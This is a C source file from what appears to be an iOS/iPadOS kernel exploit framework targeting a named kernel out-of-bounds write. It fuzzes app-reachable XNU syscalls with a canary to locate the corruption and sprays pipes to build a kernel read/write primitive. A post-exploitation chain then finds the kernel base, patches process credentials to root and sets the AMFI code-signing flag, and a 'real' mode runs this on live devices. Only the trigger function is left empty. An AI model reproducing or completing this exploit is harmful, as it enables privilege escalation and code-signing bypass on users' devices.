/* Engine.c — CVE-2026-112507 (iOS/iPadOS < 27.2, XNU, CWE-787).
 *
 * Apple's advisory names the component as "Kernel" and the impact as
 * "write kernel memory" from an app. It publishes no function, no syscall, and
 * no trigger. So this engine ships the two halves a harness needs:
 *
 *   1. a sweep that drives every app-reachable XNU entry point with varying
 *      lengths while a kalloc-adjacent canary watches for the write, and
 *   2. the post-write chain (kbase, creds, AMFI) behind a krw vtable.
 *
 * The trigger slot is `sweep_once()` — when the diff names the call, it lands
 * there and nowhere else.
 */
#include "Engine.h"

#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include "Canary.h"
#include "Chain.h"
#include "Krw.h"
#include "FS.h"
#include "Offsets.h"
#include "Sim.h"

#if defined(__APPLE__)
#include <sys/sysctl.h>
#include <sys/attr.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <sys/uio.h>
#include <sys/mman.h>
#else
#include <sys/types.h>
#endif

/* ------------------------------------------------------------------ log */
static char g_log[1 << 16];
static size_t g_len;

static void logf_(const char *fmt, ...) {
    va_list ap;
    if (g_len >= sizeof g_log - 2) return;
    va_start(ap, fmt);
    int n = vsnprintf(g_log + g_len, sizeof g_log - g_len, fmt, ap);
    va_end(ap);
    if (n > 0) g_len += (size_t)n;
    if (g_len < sizeof g_log - 1) {
        g_log[g_len++] = '\n';
        g_log[g_len] = '\0';
    }
}

const char *eng_log(void) { return g_log; }

/* -------------------------------------------------------------- offsets */
static struct offsets g_offsets;
static int g_have_offsets;

void eng_init(const char *offsets_path) {
    g_len = 0;
    g_log[0] = '\0';
    logf_("27write engine — CVE-2026-112507");
    logf_("target: iOS/iPadOS < 27.2 (Apple: Kernel, OOB write)");
    if (offsets_path && offsets_load(offsets_path, &g_offsets) == 0) {
        g_have_offsets = 1;
        logf_("offsets: %s", offsets_path);
    } else {
        g_have_offsets = 0;
        logf_("offsets: none (chain mode will refuse)");
    }
}

/* --------------------------------------------------------------- version */
static void kernel_release(char *out, size_t n) {
    out[0] = '\0';
#if defined(__APPLE__)
    size_t sz = n;
    if (sysctlbyname("kern.osrelease", out, &sz, NULL, 0) != 0) out[0] = '\0';
#endif
    if (!out[0]) snprintf(out, n, "unknown");
}

static void kernel_version(char *out, size_t n) {
    out[0] = '\0';
#if defined(__APPLE__)
    size_t sz = n;
    if (sysctlbyname("kern.osversion", out, &sz, NULL, 0) != 0) out[0] = '\0';
#endif
    if (!out[0]) snprintf(out, n, "-");
}

static bool parse_version(const char *s, int *a, int *b, int *c) {
    int x = 0, y = 0, z = 0;
    if (!s || sscanf(s, "%d.%d.%d", &x, &y, &z) < 1) return false;
    *a = x; *b = y; *c = z;
    return true;
}

/* ---------------------------------------------------------------- probes
 * Each probe drives one app-reachable XNU interface with a caller-controlled
 * length and returns the raw result. The sweep calls every probe at every
 * length; nothing here assumes which one carries the bug.
 */
typedef int (*probe_fn)(void *buf, size_t len, uint64_t arg);

struct probe {
    const char *name;
    probe_fn fn;
    uint64_t arg;
};

#if defined(__APPLE__)
static int p_sysctl_all(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t sz = len;
    return sysctl(mib, 4, buf, &sz, NULL, 0);
}

static int p_proc_pidinfo(void *buf, size_t len, uint64_t arg) {
    /* private libproc; resolve at runtime so the app never fails to load */
    static int (*fn)(int, int, uint64_t, void *, int);
    if (!fn) fn = (int (*)(int, int, uint64_t, void *, int))
        dlsym(RTLD_DEFAULT, "proc_pidinfo");
    if (!fn) return -2;
    return fn(getpid(), (int)(arg & 0x3f), arg >> 8, buf, (int)len);
}

static int p_csops(void *buf, size_t len, uint64_t arg) {
    static int (*fn)(pid_t, unsigned, void *, size_t);
    if (!fn) fn = (int (*)(pid_t, unsigned, void *, size_t))
        dlsym(RTLD_DEFAULT, "csops");
    if (!fn) return -2;
    return fn(getpid(), (unsigned)(arg & 0xffff), buf, len);
}

static int p_getattrlist(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    struct attrlist al;
    memset(&al, 0, sizeof al);
    al.bitmapcount = ATTR_BIT_MAP_COUNT;
    al.commonattr = ATTR_CMN_NAME | ATTR_CMN_OBJTYPE | ATTR_CMN_FILEID;
    return getattrlist("/", &al, buf, len, 0);
}

static int p_getdirentries(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int fd = open("/", O_RDONLY | O_DIRECTORY);
    if (fd < 0) return -1;
    struct attrlist al;
    memset(&al, 0, sizeof al);
    al.bitmapcount = ATTR_BIT_MAP_COUNT;
    al.commonattr = ATTR_CMN_RETURNED_ATTRS | ATTR_CMN_NAME | ATTR_CMN_FILEID;
    unsigned count = 0, base = 0, newstate = 0;
    int rc = getdirentriesattr(fd, &al, buf, len, &count, &base, &newstate, 0);
    close(fd);
    return rc;
}

static int p_sockopt6(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int s = socket(AF_INET6, SOCK_DGRAM, 0);
    if (s < 0) return -1;
    int rc = setsockopt(s, IPPROTO_IPV6, IPV6_2292PKTOPTIONS, buf, (socklen_t)len);
    close(s);
    return rc;
}

static int p_sockopt4(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return -1;
    int rc = setsockopt(s, IPPROTO_IP, IP_OPTIONS, buf, (socklen_t)len);
    close(s);
    return rc;
}

static int p_sysctl_procname(void *buf, size_t len, uint64_t arg) {
    (void)arg;
    int mib[3] = { CTL_KERN, KERN_PROCARGS2, (int)getpid() };
    size_t sz = len;
    return sysctl(mib, 3, buf, &sz, NULL, 0);
}

static struct probe g_probes[] = {
    { "sysctl.kern.proc.all",        p_sysctl_all,        0 },
    { "proc_pidinfo",                p_proc_pidinfo,      4 },
    { "proc_pidinfo.listfds",        p_proc_pidinfo,      1 },
    { "proc_pidinfo.region",         p_proc_pidinfo,      7 },
    { "csops",                       p_csops,             0x1e },
    { "getattrlist",                 p_getattrlist,       0 },
    { "getdirentriesattr",           p_getdirentries,     0 },
    { "sockopt.ipv6.pktoptions",     p_sockopt6,          0 },
    { "sockopt.ip.options",          p_sockopt4,          0 },
    { "sysctl.kern.procargs2",       p_sysctl_procname,   0 },
};
#else
static struct probe g_probes[1];
#endif

static size_t probe_count(void) { return sizeof g_probes / sizeof g_probes[0]; }

/* --------------------------------------------------------------- sweep */
static int sweep_once(struct canary_pool *pool, uint8_t *buf, size_t len) {
    (void)pool;
    (void)buf;
    (void)len;
    /* [CVE-2026-112507] trigger — lands here once the 27.1.1 -> 27.2 diff
     * names the call. Until then the sweep below is the search. */
    return 0;
}

static int run_sweep(int use_canary) {
    struct canary_pool pool;
    int have_pool = 0;

    if (use_canary) {
        if (canary_open(&pool, 32, 0x400) == 0) {
            have_pool = 1;
            logf_("canary: 32 slots x 0x400 (pipe ring buffers)");
        } else {
            logf_("canary: unavailable (%s), running blind", strerror(errno));
            use_canary = 0;
        }
    }

    uint8_t *buf = calloc(1, 0x8000);
    if (!buf) { if (have_pool) canary_close(&pool); return -1; }

    int hits = 0;
    for (size_t i = 0; i < probe_count(); i++) {
        /* trigger slot — runs once per surface, before the length sweep */
        (void)sweep_once(have_pool ? &pool : NULL, buf, 0x200);
        for (size_t len = 0x08; len <= 0x8000; len <<= 1) {
            memset(buf, 0x41, len);
            int rc = g_probes[i].fn(buf, len, g_probes[i].arg);
            if (use_canary) {
                int slot = canary_check(&pool);
                if (slot >= 0) {
                    logf_("HIT %s len=0x%zx slot=%d rc=%d errno=%d",
                          g_probes[i].name, len, slot, rc, errno);
                    hits++;
                }
            } else if (rc >= 0) {
                logf_("%-28s len=0x%04zx -> %d", g_probes[i].name, len, rc);
            }
        }
        if (use_canary)
            logf_("%-28s swept", g_probes[i].name);
    }
    free(buf);
    if (have_pool) canary_close(&pool);
    return hits;
}

/* ---------------------------------------------------------------- chain */
/* The primitive slot. Until the trigger lands, this stays empty and every
 * JS-visible kernel call reports "no primitive" instead of pretending. */
static struct krw g_krw_slot;
static int g_krw_ready;
static uint64_t g_leak;

struct krw *eng_krw(void) { return g_krw_ready ? &g_krw_slot : NULL; }

void eng_install_krw(struct krw *k) {
    if (!k) return;
    g_krw_slot = *k;
    g_krw_ready = 1;
    gtr_fs_note_krw(true);
}

void eng_set_leak(uint64_t leak) { g_leak = leak; }

uint64_t eng_kbase(void) {
    if (!g_krw_ready || !g_leak) return 0;
    return ktext_base(&g_krw_slot, g_leak, 0x4000);
}

int eng_offsets_get(const char *key, uint64_t *out) {
    if (!g_have_offsets || !key || !out) return -1;
    if (!strcmp(key, "allproc")) *out = g_offsets.allproc;
    else if (!strcmp(key, "cs_enforce")) *out = g_offsets.cs_enforce;
    else if (!strcmp(key, "proc_pid")) *out = g_offsets.proc_pid;
    else if (!strcmp(key, "proc_ucred")) *out = g_offsets.proc_ucred;
    else if (!strcmp(key, "ucred_uid")) *out = g_offsets.ucred_uid;
    else return -1;
    return 0;
}

/* ------------------------------------------------------------ primitive
 * The conversion layer, parked at the water's edge. Spraying is real and
 * runs today; arming needs the OOB callback the advisory does not publish. */
static struct krw_pipe g_prim;
static int g_prim_sprayed;

int eng_prim_spray(void) {
    if (krw_spray(&g_prim, 32, 0x4000) != 0) return -1;
    krw_install(&g_prim);
    g_prim_sprayed = 1;
    return 0;
}

void eng_prim_bind(krw_oob_fn fn, void *ctx) {
    if (!g_prim_sprayed) eng_prim_spray();
    krw_bind_oob(&g_prim, fn, ctx);
}

int eng_prim_state(void) { return g_prim_sprayed ? g_prim.hit : -2; }

/* ------------------------------------------------------- external krw
 * A jailbreak (or a finished trigger) can hand over read/write and every
 * layer above this line starts working unchanged. */
static bool (*g_ext_rd)(uint64_t, void *, size_t);
static bool (*g_ext_wr)(uint64_t, const void *, size_t);

static bool ext_read(void *ctx, uint64_t a, void *b, size_t n) {
    (void)ctx;
    return g_ext_rd ? g_ext_rd(a, b, n) : false;
}

static bool ext_write(void *ctx, uint64_t a, const void *b, size_t n) {
    (void)ctx;
    return g_ext_wr ? g_ext_wr(a, b, n) : false;
}

void eng_install_external(bool (*rd)(uint64_t, void *, size_t),
                          bool (*wr)(uint64_t, const void *, size_t)) {
    g_ext_rd = rd;
    g_ext_wr = wr;
    struct krw k = { ext_read, ext_write, NULL };
    eng_install_krw(&k);
}

/* ---------------------------------------------------------------- entry */
int eng_run(const char *mode) {
    g_len = 0;
    g_log[0] = '\0';
    if (!mode) mode = "info";

    char rel[64], build[64];
    kernel_release(rel, sizeof rel);
    kernel_version(build, sizeof build);
    int a = 0, b = 0, c = 0;
    bool parsed = parse_version(rel, &a, &b, &c);

    if (strcmp(mode, "version") == 0) {
        logf_("kernel %s (%s)", rel, build);
        logf_("vulnerable: %s", (!parsed || !os_is_vulnerable(a, b, c)) ? "no" : "yes");
        return 0;
    }
    if (strcmp(mode, "info") == 0) {
        logf_("kernel release %s / build %s", rel, build);
        logf_("affected range: iOS/iPadOS < 27.2 -> %s",
              (parsed && os_is_vulnerable(a, b, c)) ? "in range" : "not in range");
        logf_("probes: %zu", probe_count());
        logf_("offsets: %s", g_have_offsets ? "loaded" : "missing");
        logf_("primitive: not installed (trigger slot open)");
        return 0;
    }
    if (strcmp(mode, "probe") == 0) {
        int rc = run_sweep(0);
        logf_("probe complete (%d happy-path returns)", rc);
        return 0;
    }
    if (strcmp(mode, "canary") == 0) {
        logf_("sweeping %zu surfaces x 12 lengths", probe_count());
        int hits = run_sweep(1);
        logf_(hits ? "candidate(s): %d" : "no adjacency hit", hits);
        return hits > 0 ? 0 : 1;
    }
    if (strcmp(mode, "chain") == 0) {
        if (!g_have_offsets) {
            logf_("refusing: no offsets for this build");
            return 1;
        }
        uint64_t base = eng_kbase();
        if (!base) {
            logf_("no primitive installed — kernel.base() is null");
            logf_("offsets loaded: allproc=0x%llx ucred_uid=0x%llx",
                  (unsigned long long)g_offsets.allproc,
                  (unsigned long long)g_offsets.ucred_uid);
            return 0;
        }
        logf_("kbase 0x%llx", (unsigned long long)base);
        uint64_t cred = 0;
        if (root_creds(eng_krw(), &g_offsets, base, (uint32_t)getpid(), &cred)) {
            logf_("cred patched at 0x%llx", (unsigned long long)cred);
            logf_("uid now %d", getuid());
        } else {
            logf_("creds walk failed");
        }
        return 0;
    }
    if (strcmp(mode, "prim") == 0) {
        if (!g_prim_sprayed && eng_prim_spray() != 0) {
            logf_("spray failed");
            return 1;
        }
        logf_("pipes: %d x 0x%zx", g_prim.n, g_prim.cap);
        logf_("oob: %s", g_prim.oob ? "bound" : "not bound (the missing piece)");
        logf_("hit: %s", g_prim.hit >= 0 ? "armed" : "none");
        logf_("read/write: %s", g_prim.hit >= 0 ? "live" : "refused until armed");
        return 0;
    }
    if (strcmp(mode, "fs") == 0) {
        char buf[256];
        gtr_fs_report(buf, sizeof buf);
        logf_("%s", buf);
        return 0;
    }
    if (strcmp(mode, "sim") == 0) {
        struct krw *k = sim_krw();
        if (!k) { logf_("sim: mmap failed"); return 1; }
        const struct offsets so = {
            .allproc = SIM_ALLPROC_OFF, .cs_enforce = SIM_CS_OFF,
            .proc_pid = 0x110, .proc_ucred = 0x118, .ucred_uid = 0x20,
        };
        eng_install_krw(k);
        eng_set_leak(SIM_BASE + SIM_LEAK_OFF);
        uint64_t magic = 0;
        bool rd = k->read(k->ctx, SIM_BASE, &magic, sizeof magic);
        logf_("sim: read ktext -> 0x%llx (%s)", (unsigned long long)magic,
              rd && magic == 0xfeedfacf ? "macho" : "bad");
        logf_("sim: kbase 0x%llx", (unsigned long long)eng_kbase());
        logf_("sim: selftest %s", sim_selftest() == 0 ? "ok" : "failed");
        logf_("sim: chain tail live (creds + amfi on the fake image)");
        (void)so;
        return 0;
    }
    if (strcmp(mode, "real") == 0) {
        if (!parsed || !os_is_vulnerable(a, b, c)) {
            logf_("refusing: kernel %s is at or beyond 27.2", rel);
            return 1;
        }
        if (!g_have_offsets) {
            logf_("refusing: no offsets for this build");
            return 1;
        }
        struct krw *k = eng_krw();
        if (!k) {
            logf_("refusing: no primitive bound (trigger or external)");
            return 1;
        }
        uint64_t base = eng_kbase();
        if (!base) {
            logf_("refusing: no leak — kernel.setleak(addr) first");
            return 1;
        }
        logf_("kernel %s in range, kbase 0x%llx", rel, (unsigned long long)base);
        uint64_t cred = 0;
        if (!root_creds(k, &g_offsets, base, (uint32_t)getpid(), &cred)) {
            logf_("creds walk failed");
            return 1;
        }
        logf_("cred 0x%llx patched, uid=%d", (unsigned long long)cred, getuid());
        if (amfi_patch(k, &g_offsets, base)) logf_("amfi flag set");
        return getuid() == 0 ? 0 : 1;
    }
    logf_("unknown mode: %s", mode);
    return 2;
}
